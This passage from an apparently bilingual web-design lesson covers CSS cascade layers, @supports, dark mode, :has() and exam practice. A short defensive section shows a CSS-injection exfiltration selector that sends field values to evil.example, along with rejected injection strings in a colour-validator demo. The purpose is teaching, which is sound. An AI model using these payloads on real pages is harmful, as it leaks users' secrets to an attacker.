<span class="tok-comment">/* the whole library file goes into layer lib */</span>

@layer mine {
  .btn { background: #0b57d0; }
  <span class="tok-comment">/* low specificity, yet it still beats .toolbar .btn.primary in layer lib */</span>
}</code></pre>
<p>Two special rules you must know:</p>
<div class="lz-stack">
<div class="lz-layer"><span class="lz-k">Strongest (normal rules)</span><span class="lz-v">CSS that is <strong>in no layer</strong> — beats every layer, even with lower specificity.</span></div>
<div class="lz-layer"><span class="lz-k">Later-declared layer</span><span class="lz-v">For example <code>mine</code> — beats earlier-declared layers.</span></div>
<div class="lz-layer"><span class="lz-k">Earlier-declared layer</span><span class="lz-v">For example <code>lib</code>, then <code>reset</code> — progressively weaker.</span></div>
<div class="lz-layer"><span class="lz-k">With !important</span><span class="lz-v"><strong>Completely reversed</strong>: the <em>earlier</em> layer wins, and unlayered CSS is the weakest among <code>!important</code> declarations.</span></div>
</div>
<p>I wrote a small Node model (<code>03-layers.mjs</code>) with five situations; and the page <code>05-layers.html</code> tests the first two scenarios in a real Chrome (the button is red in way A, blue in way B):</p>
<div class="out">thứ tự layer: reset → lib → mine  (khai báo bằng @layer reset, lib, mine;)
1) lib selector dài, mine ngắn, KHÔNG layer
   =&gt; THẮNG: (không layer) .toolbar .btn.primary
2) cùng hai luật, lib trong layer lib, mine trong layer mine
   =&gt; THẮNG: mine .btn
3) lib trong layer, CSS của mình để NGOÀI layer, specificity thấp
   =&gt; THẮNG: (không layer) button
4) cả hai !important: layer khai báo TRƯỚC thắng
   =&gt; THẮNG: lib .toolbar .btn.primary !important
5) !important của lib thắng luật thường của mine
   =&gt; THẮNG: lib .toolbar .btn.primary !important</div>
<p>Scenario by scenario: (1) no layers, the library wins thanks to its long selector — the old pain. (2) put the library in layer <code>lib</code> and your CSS in layer <code>mine</code> after it: the short <code>.btn</code> still wins. (3) your CSS outside any layer wins outright. (4) and (5): with <code>!important</code> the order reverses, and an <code>!important</code> inside the library layer beats your normal rule, even if you use an <code>#id</code>.</p>
<div class="pitfall co-tieu-de"><p><strong>Trap — layer order is fixed by the FIRST appearance, and <code>!important</code> reverses it.</strong> If <code>@layer mine { … }</code> appears in a file before you declare <code>@layer reset, lib, mine;</code>, the order was already fixed by the first line. So always declare the order on the <em>very first line</em> of your CSS. Also do not scatter <code>!important</code> inside layers: it flips priorities and makes things harder to predict, not easier.</p></div>
<p>Real-world value: modern frameworks already use layers, for example newer Tailwind versions organise their CSS into layers to make overriding easy — check the documentation of the exact version you use. With <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d4-4-bootstrap">Bootstrap (lesson 4.4)</a> you can load it into a low layer and write your own CSS in a higher layer, so you do not fight it with long selectors or <code>!important</code>. To read more about organising CSS: <a href="/courses/web-foundations/learn?lessonSlug=wf-12-3-css-architecture">web-foundations lesson 12.3 — Naming and organising CSS</a>.</p>

<h3>7. How far do browsers support this? Baseline, caniuse and @supports</h3>
<p>A new feature is only useful if the <em>user's</em> browser understands it. Three trustworthy places to check:</p>
<ul>
<li><strong>caniuse.com</strong>: a table of "which browser, which version, has this feature".</li>
<li><strong>MDN</strong>: every feature page has a <strong>Browser compatibility</strong> section at the bottom.</li>
<li><strong>Baseline</strong> (web.dev/baseline): a summary label. <em>Newly available</em> means all four main browsers — Chrome, Edge, Firefox, Safari — support it; <em>Widely available</em> means that has been true for about 30 months; <em>Limited availability</em> means not all four yet.</li>
</ul>
<table>
<thead><tr><th>Feature</th><th>Support level (roughly)</th><th>Usable in a course project?</th></tr></thead>
<tbody>
<tr><td>CSS variables, <code>prefers-color-scheme</code></td><td>For a long time, in every current browser</td><td>Yes, use freely</td></tr>
<tr><td><code>@layer</code></td><td>All four browsers since about 2022</td><td>Yes</td></tr>
<tr><td>Container queries (size)</td><td>All four since about early 2023</td><td>Yes</td></tr>
<tr><td>CSS nesting, <code>:has()</code></td><td>All four since about late 2023</td><td>Yes, with a fallback if visitors use old devices</td></tr>
<tr><td><code>light-dark()</code>, <code>@property</code></td><td>Newer still</td><td>Check caniuse before using</td></tr>
<tr><td>Experimental features (for example <code>animation-timeline</code>)</td><td>May be only a few browsers</td><td>Use only as an "extra nicety"</td></tr>
</tbody>
</table>
<p>I give the years above only so you get a feeling for how new each one is; look up exact figures on caniuse/MDN because those pages are always updated. The standard strategy is called <strong>progressive enhancement</strong>: write the version that works everywhere first, then add the new feature on top, wrapped in <code>@supports</code> (asking the browser "do you understand this?").</p>
<pre><code class="language-css">.card { padding: 1rem; }
<span class="tok-comment">/* the "works everywhere" version comes first */</span>

@supports selector(:has(a)) {
  .card:has(img) { display: grid; grid-template-columns: 96px 1fr; }
}
<span class="tok-comment">/* a browser that does not understand :has() skips the whole block */</span>

@supports (container-type: inline-size) {
  .slot { container-type: inline-size; }
}</code></pre>
<p>Remember a CSS rule: if <strong>one</strong> selector in a comma-separated list is invalid (for example an old browser does not know <code>:has()</code>), <strong>the whole rule is dropped</strong>, including the old selectors beside it. So do not merge a new selector with an old one in the same rule. The page <code>06-supports.html</code> uses <code>CSS.supports()</code> to print which features your browser has.</p>
<div class="pitfall co-tieu-de"><p><strong>Trap — it looks good in Chrome so you submit.</strong> You opened the page in only one browser, so you do not know what the grader or the client uses. How to avoid it: open at least one other browser (Firefox or Safari/Edge), ask yourself "if <code>:has()</code> does not work, is the page still usable?", and make sure the answer is "yes".</p></div>

<h3>Attacker's corner: CSS can also be abused to steal data</h3>
<p>CSS sounds harmless, but if an attacker can inject CSS into your page (for example a page where users paste a "custom theme", or an XSS filter that forgot the <code>style</code> attribute), attribute selectors combined with <code>url()</code> can leak data. The technique is called <strong>CSS injection / CSS exfiltration</strong>:</p>
<pre><code class="language-css">input[value^="a"] { background: url(https://evil.example/log?first=a); }
<span class="tok-comment">/* AN ATTACKER who can inject CSS: if the field's value starts with "a" the browser fetches this URL by itself */</span></code></pre>
<p>The idea: if a field's value starts with the letter "a", the browser <em>by itself</em> sends a request to the attacker's server; repeat for each character and a secret string in an attribute can be guessed step by step. No JavaScript needs to run.</p>
<p><strong>How to defend:</strong> (1) do not let users inject raw CSS or the <code>style</code> attribute; (2) for custom themes, <strong>accept only checked values</strong>, for example a colour in the form <code>#rrggbb</code> (the regex you learned in <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d3-9-validate-form">lesson 3.9</a>); (3) set a Content-Security-Policy that limits where the page may load images/CSS from; (4) never keep secrets (tokens) in readable HTML attributes. The colour check below is pure logic that runs in Node (<code>07-theme-validate.mjs</code>); in the browser you call it before <code>setProperty</code>:</p>
<div class="out">"#0B57D0"                                        =&gt; {"ok":true,"css":"--brand: #0b57d0"}
"#c62828"                                        =&gt; {"ok":true,"css":"--brand: #c62828"}
"red"                                            =&gt; {"ok":false,"ly_do":"không phải #rrggbb"}
"url(https://evil.example/log?x=1)"              =&gt; {"ok":false,"ly_do":"không phải #rrggbb"}
"#fff; } body { display:none"                    =&gt; {"ok":false,"ly_do":"không phải #rrggbb"}
"red;background:url(//evil.example/p.png)"       =&gt; {"ok":false,"ly_do":"không phải #rrggbb"}</div>
<p>Only the two values in the exact <code>#rrggbb</code> form get through; colour names, <code>url(...)</code> and strings that try to "escape" the declaration are all blocked. The snippet illustrates the "check against an allow-list" principle; it is not a complete filter for every system.</p>
<div class="callout danger">Remember: <strong>never</strong> concatenate a string typed by a user straight into CSS or into <code>style.setProperty</code>. If you want users to pick a colour, let them choose from a ready palette or check it with a regex as above.</div>

<h3>Hands-on, step by step: see the six tools with your own eyes</h3>
<p>Create a folder <code>bai-a3</code> and copy all the files from <code>chay/wed201c-d7-3-css-hien-dai/</code> into it (or retype each snippet from the lesson). Use Chrome or Edge, and open the files with Live Server (see <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d1-5-web-chay-the-nao">lesson 1.5</a>) or by double-clicking. Mac and Windows both work.</p>
<p><strong>Step 1 — Variables and dark mode.</strong> Open <code>01-bien-theme.html</code>. Press <em>F12</em> (or right-click → Inspect), choose the <strong>Elements</strong> tab, click the <code>&lt;html&gt;</code> element; in the <strong>Styles</strong> pane you see every variable <code>--bg</code>, <code>--brand</code>…. Click the value of <code>--brand</code> and type <code>#c62828</code>: the button turns red at once, without reloading. Then open the DevTools three-dot menu → <strong>More tools → Rendering</strong>, find <em>Emulate CSS media feature prefers-color-scheme</em> and choose <em>dark</em>: the whole page goes dark. Click the button <em>Đổi sáng / tối</em> (Switch light / dark): in Elements you see <code>&lt;html data-theme="dark"&gt;</code> appear; under <strong>Application → Local storage</strong> there is a key <code>theme</code>. Reload the page: no light flash.</p>
<p><strong>Step 2 — :has().</strong> Open <code>02-has.html</code>. Type <code>abc</code> into the Email field: the border and text turn red (typed and invalid); change it to <code>a@b.vn</code>: red disappears. Of the first two cards only the one with an image uses two columns — try deleting the <code>&lt;img&gt;</code> in Elements and the card instantly returns to one column. Tick the box <em>Bật nền tối (không JS)</em> (Dark background, no JS): the whole page goes dark with <strong>no line of JavaScript</strong> (look at the <code>&lt;style&gt;</code> part, the rule <code>:root:has(#toi:checked)</code>).</p>
<p><strong>Step 3 — Container query.</strong> Open <code>03-container.html</code>. Two identical cards: one in the narrow left column (stacked), one in the wide main column (side by side). Drag the bottom-right corner of the dashed frame (the <code>resize</code> property) to shrink the right frame below about 440px (420px of content plus padding and border): the card flips to stacked although you did not change the window. In Elements, Chrome/Edge usually show a <em>container</em> badge beside <code>div.slot</code>. Notice the heading size also scales thanks to <code>cqi</code>.</p>
<p><strong>Step 4 — Nesting.</strong> Open <code>04-nesting.html</code>, then change the <code>&lt;link&gt;</code> line to <code>04-phang.css</code> and reload: the page must look identical. Select a <code>.card</code> in Elements and see how the Styles pane shows the nested rules. Narrow the window below 600px: the card padding shrinks (the nested <code>@media</code> rule).</p>
<p><strong>Step 5 — Layers.</strong> Open <code>05-layers.html</code>: the button is blue (way B). Open <code>&lt;style&gt;</code>, comment out way B and uncomment way A, then reload: the button turns <strong>red</strong> because <code>.toolbar .btn.primary</code> (0,3,0) is stronger than <code>.btn</code> (0,1,0) when there are no layers. In the Styles pane you usually see the layer name next to the rule.</p>
<p><strong>Step 6 — Support.</strong> Open <code>06-supports.html</code>: a ✅/❌ list shows what <em>your</em> browser supports. Open it in another browser too and compare. The last line (<code>animation-timeline</code>) is an example of a newer feature — the result depends on your machine.</p>
<p><strong>Step 7 — Run the Node programs.</strong> Open a terminal in the folder <code>bai-a3</code> (Node.js needed) and run each command; the output must match the blocks above:</p>
<pre><code class="language-bash">node 01-bien-css.mjs
node 02-specificity.mjs
node 03-layers.mjs
node 04-container.mjs
node 05-audit.mjs
node 06-contrast.mjs
node 07-theme-validate.mjs</code></pre>
<p>File <code>05-audit.mjs</code> is a "token audit" tool: it counts declared variables, uses of <code>var()</code> and lines with hard-coded colours. Real output on the first two files:</p>
<div class="out">01-theme.css     khai báo biến: 23 | dùng var(): 12 | dòng màu viết cứng: 0 | color-scheme: có | prefers-color-scheme: có | @layer: không | @container: không
04-nesting.css   khai báo biến:  0 | dùng var():  8 | dòng màu viết cứng: 1 | color-scheme: không | prefers-color-scheme: không | @layer: không | @container: không</div>
<p>Run it on your own project's CSS: if the "hard-coded colour lines" column is still large, that is where to switch to variables.</p>

<h3>🎯 What the exam asks</h3>
<p>Honestly: the course's TE leans on basic CSS syntax, units, the box model and selectors. The modern features in this lesson rarely appear verbatim, but CSS-variable syntax, <code>@media</code>, specificity and pseudo-classes can, and the PE may need you to build dark mode or a fluid layout. Below are questions I wrote in scenario style (not real exam questions).</p>
<ol>
<li><strong>Question 1.</strong> What is the correct way to declare a CSS variable holding the brand colour? A) <code>$brand: red;</code> B) <code>--brand: red;</code> C) <code>var brand = red;</code> D) <code>@brand: red;</code><br><strong>Answer: B.</strong> CSS variables always start with <code>--</code>. A is Sass syntax and D is Less syntax — the two most tempting traps.</li>
<li><strong>Question 2.</strong> How do you use the variable <code>--brand</code> as the text colour? A) <code>color: --brand;</code> B) <code>color: var(--brand);</code> C) <code>color: $(--brand);</code> D) <code>color: get(--brand);</code><br><strong>Answer: B.</strong> You must go through <code>var()</code>; A lacks <code>var()</code> so the browser ignores the declaration.</li>
<li><strong>Question 3.</strong> Which element does <code>.card:has(img)</code> select? A) Every <code>img</code> inside <code>.card</code> B) A <code>.card</code> that contains at least one <code>img</code> C) A <code>.card</code> that sits inside an <code>img</code> D) An <code>img</code> right after <code>.card</code><br><strong>Answer: B.</strong> The part before <code>:has()</code> is what gets selected. A is the trap: that would be <code>.card img</code>.</li>
<li><strong>Question 4.</strong> Which block runs when the operating system uses dark mode? A) <code>@media (dark-mode: on)</code> B) <code>@media (prefers-color-scheme: dark)</code> C) <code>@media (color: dark)</code> D) <code>@dark { }</code><br><strong>Answer: B.</strong> The feature is called <code>prefers-color-scheme</code>; only B is a valid feature with a valid value. C uses a real feature, <code>color</code> (it measures colour bits), but <code>dark</code> is not a value it accepts. A and D do not exist in CSS.</li>
<li><strong>Question 5.</strong> A card in a narrow column must stack, and in a wide column must lay out sideways, in the same window. What do you use? A) <code>@media (min-width)</code> B) <code>@container</code> on the wrapper of the card C) <code>!important</code> D) <code>float</code><br><strong>Answer: B.</strong> A media query measures the window so it cannot tell the two places apart (A is the most tempting option).</li>
</ol>
<p><strong>PE-style task:</strong> "The button must change colour with the operating system's light/dark mode". A correct direction:</p>
<pre><code class="language-css"><span class="tok-comment">/* Sample PE task: a button that follows light/dark mode */</span>
:root { --btn: #0b57d0; }
@media (prefers-color-scheme: dark) { :root { --btn: #8ab4f8; } }
.btn { background: var(--btn); }</code></pre>
<p>Common ways to lose marks: hard-coding the colour in <code>.btn</code> instead of using a variable; misspelling <code>prefers-color-scheme</code>; forgetting the closing <code>}</code> of <code>@media</code>; putting the variable on <code>.btn</code> when it is needed on <code>:root</code>. Elimination tip for multiple choice: on seeing "size of the window" think <code>@media</code>; on seeing "size of the container/parent" think <code>@container</code>; on seeing <code>--</code> or <code>var(</code> think CSS variables. Review the whole exam in <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d6-1-on-te">lesson T.1</a>.</p>

<h3>How teams work in production</h3>
<ul>
<li><strong>Design tokens</strong>: designers define colours/spacing/font sizes in Figma, developers mirror them as CSS variables on <code>:root</code>. Design changes one token, code changes one line. Many teams forbid hard-coded colours outside the token file.</li>
<li><strong>Dark mode</strong>: follow the operating system first, plus a manual button saved in <code>localStorage</code>. Frameworks such as Bootstrap 5.3 support it out of the box via the <code>data-bs-theme</code> attribute (see <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d4-4-bootstrap">lesson 4.4</a>).</li>
<li><strong>Reusable components</strong>: a company's UI library (cards, price tables) often uses container queries so a component is right wherever it is placed; media queries are for the page frame.</li>
<li><strong>Target browsers</strong>: the team agrees a list of browsers to support (often taken from real user data), then picks features by Baseline. In code review the question "does this feature work in our target browsers?" is very common.</li>
<li><strong>Tailwind/React</strong>: utility frameworks such as Tailwind (the <a href="/courses/tailwind-css">Tailwind CSS</a> course) and the way styles are handled in React (<a href="/courses/react/learn?lessonSlug=rx-13-2-hook-styling">react lesson 13.2 — styling</a>) all stand on the same ideas: CSS variables, containers, layers. Learn plain CSS well and moving to them is quick. A Next.js site like cuongthai.com is the same (see the <a href="/courses/nextjs">Next.js</a> course).</li>
<li><strong>To go deeper on organising CSS:</strong> <a href="/courses/web-foundations/learn?lessonSlug=wf-12-3-css-architecture">web-foundations lesson 12.3</a>; on responsive design in general: <a href="/courses/web-foundations/learn?lessonSlug=wf-3-5-responsive">web-foundations lesson 3.5 — Responsive design</a>.</li>
</ul>
<div class="note-ct">On a site like cuongthai.com: adding dark mode means gathering every colour into variables first (the real work), and only then adding the <code>prefers-color-scheme</code> block and a switch. Do it in the opposite order and you will edit hundreds of places.</div>

<h3>What interviewers ask</h3>
<ol>
<li><strong>"How do CSS variables differ from Sass variables?"</strong> Short answer: Sass variables are compiled away before run time; CSS variables live in the browser, inherit down the element tree and can change at run time via JavaScript or DevTools, so they support dynamic theming. One more sentence about the "variable pointing to a variable is frozen where declared" trap will impress.</li>
<li><strong>"How does a container query differ from a media query? When do you use which?"</strong> A media query measures the window; a container query measures the nearest container that has <code>container-type</code>. Use media for the page frame, container for components reused in many places. Add: it measures the <em>content box</em> and does not style the container itself.</li>
<li><strong>"How does a site support dark mode, and how do you avoid the flash?"</strong> CSS variables + <code>prefers-color-scheme</code> + <code>color-scheme</code>; add a manual switch saved in <code>localStorage</code>, set <code>data-theme</code> with a tiny script in <code>&lt;head&gt;</code> before the first paint; check contrast pair by pair.</li>
<li><strong>Bonus:</strong> "What problem do cascade layers solve?" — they let you decide the priority order between your CSS and library CSS without <code>!important</code> or long selectors; remember to add that with <code>!important</code> the order reverses.</li>
</ol>

<h3>🧪 Practice (15–20 min)</h3>
<div class="callout ok"><ol>
<li>Take your project page (or <code>01-bien-theme.html</code>) and run <code>node 05-audit.mjs your-css-file.css</code> (put the file next to <code>05-audit.mjs</code>). Write down the number of "hard-coded colour" lines.</li>
<li>Gather every repeated colour into 5–6 variables on <code>:root</code> (<code>--bg</code>, <code>--text</code>, <code>--brand</code>…) and replace the uses with <code>var()</code>. Run the audit again: the number of hard-coded colour lines must drop clearly.</li>
<li>Add a <code>@media (prefers-color-scheme: dark)</code> block that changes the variable values, and <code>color-scheme: light dark</code>. Turn on Emulate dark in DevTools to look; fix every spot that still glares.</li>
<li>Run <code>06-contrast.mjs</code> with your colours (edit the palette in the file): every normal-text pair must reach 4.5:1.</li>
<li>Pick one component (product/article card) of the project, wrap it in a container with <code>container-type: inline-size</code> and write an <code>@container</code> that switches the layout stacked ↔ sideways.</li>
</ol><p><strong>Done when:</strong> the page switches light/dark under DevTools Emulate with no hard-to-read text left; <code>06-contrast.mjs</code> prints "ĐẠT" (pass) for all your normal-text pairs; the card changes layout when you drag the frame (not the window); and you can say in one sentence why you used a container instead of a media query there.</p></div>

<h3>🗂 Key terms</h3>
<div class="kv-grid">
<div class="kv"><span class="k">Custom property (CSS variable)</span><span class="v">A named value starting with <code>--</code>, used with <code>var()</code>, inherited down the tree.</span></div>
<div class="kv"><span class="k">Design token</span><span class="v">A named design value (colour, spacing) used as the shared source for the whole team.</span></div>
<div class="kv"><span class="k">prefers-color-scheme</span><span class="v">A media feature telling whether the user chose light or dark in their operating system.</span></div>
<div class="kv"><span class="k">:has()</span><span class="v">A pseudo-class that selects an element by what is inside it or beside it.</span></div>
<div class="kv"><span class="k">Container query</span><span class="v">An <code>@container</code> condition based on the container's size instead of the window's.</span></div>
<div class="kv"><span class="k">Nesting</span><span class="v">Writing child rules inside a parent rule; <code>&amp;</code> stands for the parent selector.</span></div>
<div class="kv"><span class="k">Cascade layer</span><span class="v">A group of rules with a priority order declared by <code>@layer</code>, checked before specificity.</span></div>
<div class="kv"><span class="k">Baseline</span><span class="v">A summary label of support in the four main browsers (newly available, widely available).</span></div>
</div>

<h3>📌 Summary</h3>
<ul>
<li>CSS variables (<code>--name</code> + <code>var()</code>) inherit down the tree and can change at run time; a variable pointing to a variable is frozen where it is declared.</li>
<li>Dark mode = swapping variable values with <code>prefers-color-scheme</code>, plus <code>color-scheme</code> and a manual switch; always check contrast pair by pair.</li>
<li><code>:has()</code> selects the element before it by the condition in brackets; its specificity equals its strongest argument; write it narrow.</li>
<li>A container query measures the content box of the nearest container with <code>container-type</code>: use it for components, and <code>@media</code> for the page frame.</li>
<li>Nesting uses <code>&amp;</code> for the parent selector and does not concatenate like Sass; <code>@layer</code> lets you rank priorities — a later layer wins, no-layer beats layers, <code>!important</code> reverses the order.</li>
<li>Check Baseline/caniuse before using a feature, wrap new features in <code>@supports</code>, and never put a user-typed string straight into CSS.</li>
</ul>

<a class="link-card" href="https://developer.mozilla.org/en-US/docs/Web/CSS/Using_CSS_custom_properties" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">MDN — Using CSS custom properties</span><span class="lc-sub">var() syntax, fallback values and inheritance of CSS variables, with examples.</span></span>
</a>
<a class="link-card" href="https://developer.mozilla.org/en-US/docs/Web/CSS/:has" target="_blank" rel="noopener">
  <span class="lc-ico">🔍</span>
  <span class="lc-body"><span class="lc-title">MDN — :has()</span><span class="lc-sub">Syntax, examples and limits of :has(), with a browser compatibility table.</span></span>
</a>
<a class="link-card" href="https://developer.mozilla.org/en-US/docs/Web/CSS/CSS_containment/Container_queries" target="_blank" rel="noopener">
  <span class="lc-ico">📦</span>
  <span class="lc-body"><span class="lc-title">MDN — Container queries</span><span class="lc-sub">How to set container-type, write @container and use the cqi/cqw units.</span></span>
</a>
<a class="link-card" href="https://developer.mozilla.org/en-US/docs/Web/CSS/@layer" target="_blank" rel="noopener">
  <span class="lc-ico">🧱</span>
  <span class="lc-body"><span class="lc-title">MDN — @layer</span><span class="lc-sub">How to declare layer order and the priority rules, including with !important.</span></span>
</a>
<a class="link-card" href="https://web.dev/baseline" target="_blank" rel="noopener">
  <span class="lc-ico">🌐</span>
  <span class="lc-body"><span class="lc-title">web.dev — Baseline</span><span class="lc-sub">Explains the Newly available / Widely available labels and how to use them when choosing features.</span></span>
</a>
<h3>📚 Full course material</h3>
<ul>
<li><a href="/courses/web-foundations/learn?lessonSlug=wf-12-4-tokens-theming">web-foundations lesson 12.4 — Design tokens and light/dark mode</a>: builds a token system and dark mode from scratch in a project, complementing this lesson.</li>
<li><a href="/courses/web-foundations/learn?lessonSlug=wf-12-3-css-architecture">web-foundations lesson 12.3 — Naming and organising CSS</a>: how to name classes and split files so CSS does not get messy in a large project.</li>
<li><a href="/courses/web-foundations/learn?lessonSlug=wf-3-5-responsive">web-foundations lesson 3.5 — Responsive design</a>: the groundwork of media queries and responsive layouts, linking to the container-query section above.</li>
<li><a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d7-4-seo-hieu-nang">Lesson A.4 — SEO and performance</a>: the next lesson in the advanced part.</li>
</ul>
</div>

<div class="ml-vi">
<span class="eyebrow">WED201c · Nâng cao · Bài A.3 · CSS hiện đại</span>
<h2>CSS hiện đại: sáu công cụ mới giúp viết ít mã hơn, để giao diện tự thích nghi và đổi chế độ tối chỉ trong vài dòng</h2>
<p class="lead">Mấy năm gần đây CSS thêm nhiều thứ mà trước kia phải nhờ JavaScript hoặc Sass: <strong>biến CSS (custom properties)</strong>, <strong>chế độ tối (dark mode)</strong>, <strong>:has()</strong> (chọn phần tử cha theo con), <strong>container query</strong> (đổi bố cục theo bề rộng của khung chứa), <strong>nesting</strong> (viết CSS lồng nhau) và <strong>cascade layers</strong> (xếp tầng ưu tiên). Học xong bài này bạn tự tay làm được một trang đổi sáng/tối, một thẻ tự đổi bố cục theo chỗ đặt, và biết tra xem trình duyệt có hỗ trợ tính năng nào trước khi dùng.</p>

<h3>Bài này nằm ở đâu trong môn (và vì sao đáng học)</h3>
<p>Phần nền của bài nằm ở các MOOC bạn đã học: selector và specificity (độ ưu tiên của selector) thuộc <strong>MOOC 2 – Module 1–2, buổi 4</strong> (<a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d2-6-selector-specificity">bài 2.6</a>); pseudo-class (lớp giả như <code>:hover</code>) thuộc <strong>MOOC 2 – Module 3, buổi 5</strong> (<a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d2-9-vi-tri-hieu-ung">bài 2.9</a>); media query thuộc <strong>MOOC 4 – Module 1–2, buổi 8</strong> (<a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d4-2-media-query">bài 4.2</a>). Bài <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-nang-cao">A.1</a> đã giới thiệu lướt biến CSS, chế độ tối và container query trong vài chục dòng. Bài này đi <strong>sâu hơn</strong>: giải thích từng thứ hoạt động ra sao, thêm <code>:has()</code>, nesting, cascade layers và cách kiểm tra mức hỗ trợ của trình duyệt. Tất cả đều <strong>vượt giáo trình</strong> của môn; đề TE hiếm khi hỏi trực tiếp, nhưng biến CSS, <code>@media</code> và specificity thì có thể gặp, và đi làm bạn sẽ dùng hằng ngày.</p>
<p>Ba tình huống thật bạn sẽ gặp:</p>
<ul>
<li><strong>Đồ án SWP391 của nhóm</strong>: thầy yêu cầu đổi màu chủ đạo từ xanh sang cam. Nếu màu xanh được viết cứng ở 40 chỗ, bạn sửa 40 chỗ và sót vài chỗ. Nếu nó là một biến CSS, bạn sửa đúng một dòng.</li>
<li><strong>OJT ở công ty</strong>: bạn được giao làm "thẻ khoá học" dùng ở cả sidebar hẹp lẫn trang chính rộng. Dùng media query thì thẻ không biết nó đang nằm ở đâu; dùng container query thì thẻ tự biết.</li>
<li><strong>Một site thật như cuongthai.com</strong>: muốn thêm chế độ tối thì cách ít đau nhất là gom mọi màu vào biến, rồi chỉ đổi giá trị biến khi chuyển chế độ.</li>
</ul>
<div class="callout ok">Bài này <strong>không</strong> nhắc lại cú pháp selector hay cách tính specificity (xem <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d2-6-selector-specificity">bài 2.6</a> và <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-cascade">bài 2.3</a>), cũng không nhắc lại media query và mobile-first (<a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d4-2-media-query">bài 4.2</a>). Phần nền về token thiết kế và chế độ sáng/tối bạn đã gặp ở khoá Courses: <a href="/courses/web-foundations/learn?lessonSlug=wf-12-4-tokens-theming">web-foundations bài 12.4 — Token thiết kế và chế độ sáng/tối</a>. Ở đây mình đi theo hướng đề thi và đồ án WED201c, đồng thời thêm <code>:has()</code>, container query, nesting và layers.</div>

<h3>Bức tranh lớn: sáu "nỗi đau" cũ và sáu công cụ mới</h3>
<p>Mỗi công cụ trong bài sinh ra để chữa một nỗi đau cụ thể. Nắm cặp "nỗi đau → công cụ" là nhớ được cả bài. Một liên tưởng đời thường cho dễ nhớ: hãy hình dung CSS là cách bạn trang trí một ngôi nhà.</p>
<div class="lz-map">
<div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">Biến CSS — như hộp sơn có nhãn</div><div class="lz-nsub">Nỗi đau: một màu viết cứng ở 40 chỗ. Cách chữa: đặt tên một lần (<code>--brand</code>), dùng ở mọi nơi bằng <code>var(--brand)</code>. Đổi hộp sơn, mọi bức tường đổi theo.</div></div></div>
<div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">prefers-color-scheme — như công tắc đèn theo giờ</div><div class="lz-nsub">Nỗi đau: người dùng bật chế độ tối ở máy mà trang vẫn chói. Cách chữa: hỏi trình duyệt "người này thích sáng hay tối?" rồi đổi giá trị biến.</div></div></div>
<div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">:has() — như hỏi "nhà này có trẻ con không?"</div><div class="lz-nsub">Nỗi đau: CSS không chọn được cha theo con (thẻ có ảnh khác thẻ không ảnh). Cách chữa: <code>.card:has(img)</code>.</div></div></div>
<div class="lz-node"><span class="lz-badge">4</span><div class="lz-nbody"><div class="lz-ntitle">Container query — như quần áo co theo tủ, không theo phòng</div><div class="lz-nsub">Nỗi đau: media query chỉ biết bề rộng cửa sổ, không biết thẻ nằm ở cột hẹp hay rộng. Cách chữa: <code>@container</code> đo khung chứa.</div></div></div>
<div class="lz-node"><span class="lz-badge">5</span><div class="lz-nbody"><div class="lz-ntitle">Nesting — như thư mục con</div><div class="lz-nsub">Nỗi đau: gõ lại <code>.card</code> mười lần. Cách chữa: viết luật con bên trong luật cha.</div></div></div>
<div class="lz-node"><span class="lz-badge">6</span><div class="lz-nbody"><div class="lz-ntitle">Cascade layers — như ngăn kéo đánh số ưu tiên</div><div class="lz-nsub">Nỗi đau: CSS thư viện (Bootstrap…) có specificity cao, đè mất CSS của mình, phải chữa bằng <code>!important</code>. Cách chữa: xếp CSS vào tầng, tầng sau thắng tầng trước.</div></div></div>
</div>
<p>Cuối bài còn một chủ đề thực tế không kém: <strong>trình duyệt hỗ trợ tới đâu</strong>. Công cụ hay đến mấy mà người dùng mở bằng trình duyệt cũ thì trang vẫn phải dùng được.</p>

<h3>1. Biến CSS (custom properties): đặt tên một lần, dùng mọi nơi</h3>
<p><strong>Biến CSS</strong> có tên chính thức là <strong>custom property</strong> (thuộc tính tự đặt). Tên luôn bắt đầu bằng hai dấu gạch ngang <code>--</code>, và được dùng bằng hàm <code>var()</code>. Thường khai báo ở <code>:root</code> (chính là thẻ <code>&lt;html&gt;</code>) để mọi phần tử đều thấy.</p>
<pre><code class="language-css">:root {
  --brand: #0b57d0;      <span class="tok-comment">/* màu chủ đạo của cả site */</span>
  --space: 1rem;
}
.btn  { background: var(--brand); padding: var(--space); }
.link { color: var(--brand); }</code></pre>
<p>Vài điều cần nhớ, đúng với mọi trình duyệt hiện nay:</p>
<ul>
<li><strong>Phân biệt hoa/thường</strong>: <code>--Brand</code> và <code>--brand</code> là hai biến khác nhau.</li>
<li><strong>Có kế thừa</strong> (inherit) như <code>color</code>: gắn biến ở <code>.card</code> thì chỉ các con của <code>.card</code> thấy. Đây là điểm khác lớn với biến Sass: biến Sass biến mất lúc build, còn biến CSS <strong>sống trong trình duyệt</strong>, nên đổi được lúc chạy (A.1 đã nhắc ý này).</li>
<li><strong>Giá trị dự phòng (fallback)</strong>: <code>var(--x, dự-phòng)</code> dùng giá trị sau dấu phẩy khi <code>--x</code> chưa được định nghĩa. Có thể lồng nhiều tầng.</li>
<li><strong>JavaScript đọc/ghi được</strong> bằng <code>setProperty</code> và <code>getPropertyValue</code> — nền tảng của nút đổi giao diện.</li>
</ul>
<pre><code class="language-css">.card { color: var(--text-card, var(--text, black)); }
<span class="tok-comment">/* thử --text-card trước, rồi --text, cuối cùng mới black */</span></code></pre>
<pre><code class="language-javascript">document.documentElement.style.setProperty('--brand', '#c62828');
<span class="tok-comment">// đổi màu chủ đạo của cả trang bằng một dòng</span>
